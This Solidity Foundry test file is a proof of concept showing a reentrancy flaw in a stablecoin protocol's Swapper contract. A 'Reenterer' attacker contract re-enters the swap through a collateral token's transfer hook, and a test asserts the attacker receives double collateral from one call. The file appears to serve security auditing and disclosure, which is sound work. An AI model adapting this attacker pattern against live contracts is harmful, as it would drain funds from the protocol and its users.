// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.19;

import "forge-std/Test.sol";

import { Swapper } from "../contracts/transmuter/facets/Swapper.sol";
import { ISwapper } from "interfaces/ISwapper.sol";
import { IAgToken } from "interfaces/IAgToken.sol";
import { LibStorage as s } from "../contracts/transmuter/libraries/LibStorage.sol";
import { TransmuterStorage, Collateral } from "../contracts/transmuter/Storage.sol";
import { BASE_27 } from "../contracts/utils/Constants.sol";

/// @dev Subclass of the target that only adds an initializer for the diamond storage
/// so a bare deployment can be configured with one accepted collateral and an agToken.
contract SwapperHarness is Swapper {
    function init(address agToken_, address collat_, uint8 decimals_, uint256 issued_) external {
        TransmuterStorage storage ts = s.transmuterStorage();
        ts.agToken = IAgToken(agToken_);
        ts.normalizer = uint128(BASE_27);
        ts.normalizedStables = uint128(issued_);

        Collateral storage c = ts.collaterals[collat_];
        c.isMintLive = 1;
        c.isBurnLive = 1;
        c.isManaged = 0;
        c.onlyWhitelisted = 0;
        c.decimals = decimals_;
        c.normalizedStables = uint216(issued_);
        c.xFeeMint = new uint64[](1);
        c.yFeeMint = new int64[](1);
        c.xFeeBurn = new uint64[](1);
        c.yFeeBurn = new int64[](1);
    }
}

/// @dev A minimal stablecoin: burnSelf reduces the burner's balance directly.
contract MockAgToken {
    string public name = "agToken";
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function burnSelf(uint256 amount, address burner) external {
        balanceOf[burner] -= amount;
        totalSupply -= amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

/// @dev Collateral token whose transfer optionally pokes a recipient hook via a bare
/// value-send once per run. The hook is used to drive a re-entrant swap.
contract MockCollateral {
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    bool public armed;
    bool public entered;
    address public hook;

    receive() external payable {}

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function setHook(address hook_) external {
        hook = hook_;
    }

    function arm() external {
        armed = true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        if (armed && !entered) {
            entered = true;
            payable(hook).call{ value: 1 }("");
        }
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

/// @dev Attacker that burns once at the top level and, when its receive hook fires
/// mid-transfer, re-enters the swapper to burn a second time.
contract Reenterer {
    address public swapper;
    address public agToken;
    address public collateral;
    uint256 public amountIn;
    bool public shouldReenter;

    function setup(address swapper_, address agToken_, address collateral_, uint256 amountIn_) external {
        swapper = swapper_;
        agToken = agToken_;
        collateral = collateral_;
        amountIn = amountIn_;
    }

    function attack() external {
        shouldReenter = true;
        ISwapper(swapper).swapExactInput(amountIn, 0, agToken, collateral, address(this), 0);
    }

    receive() external payable {
        if (shouldReenter) {
            shouldReenter = false;
            ISwapper(swapper).swapExactInput(amountIn, 0, agToken, collateral, address(this), 0);
        }
    }
}

contract ReentrancyProof is Test {
    SwapperHarness internal harness;
    MockAgToken internal agToken;
    MockCollateral internal collateral;
    Reenterer internal reenterer;

    uint256 internal constant AMOUNT = 100e18;
    uint256 internal constant ISSUED = 1000e18;

    // Reference to the deployment typed as the target contract itself.
    Swapper internal target;

    function setUp() public {
        agToken = new MockAgToken();
        collateral = new MockCollateral();
        harness = new SwapperHarness();
        target = Swapper(address(harness));
        harness.init(address(agToken), address(collateral), 18, ISSUED);

        // The protocol holds collateral backing the issued stablecoins.
        collateral.mint(address(harness), ISSUED);

        reenterer = new Reenterer();
        reenterer.setup(address(harness), address(agToken), address(collateral), AMOUNT);
        collateral.setHook(address(reenterer));

        // Attacker owns stablecoins worth two burns.
        agToken.mint(address(reenterer), 2 * AMOUNT);

        // Fund the collateral token with wei for the recipient poke.
        vm.deal(address(collateral), 1 ether);
    }

    /// @notice Baseline: a single burn with the hook disarmed pays out exactly one tranche.
    function testSingleBurnTransfersOnce() public {
        reenterer.attack();
        assertEq(collateral.balanceOf(address(reenterer)), AMOUNT);
    }

    /// @notice Proof: with no re-entrancy guard, the collateral transfer during the first
    /// burn re-enters the swapper and a second burn executes inside the same top-level call,
    /// so the attacker receives two collateral payouts from one attack() call. A guard makes
    /// the nested swap revert (swallowed by the value-send), leaving a single payout.
    function testReentrantBurnDoublesCollateral() public {
        collateral.arm();
        reenterer.attack();
        uint256 drained = collateral.balanceOf(address(reenterer));
        assertEq(drained, 2 * AMOUNT);
    }
}
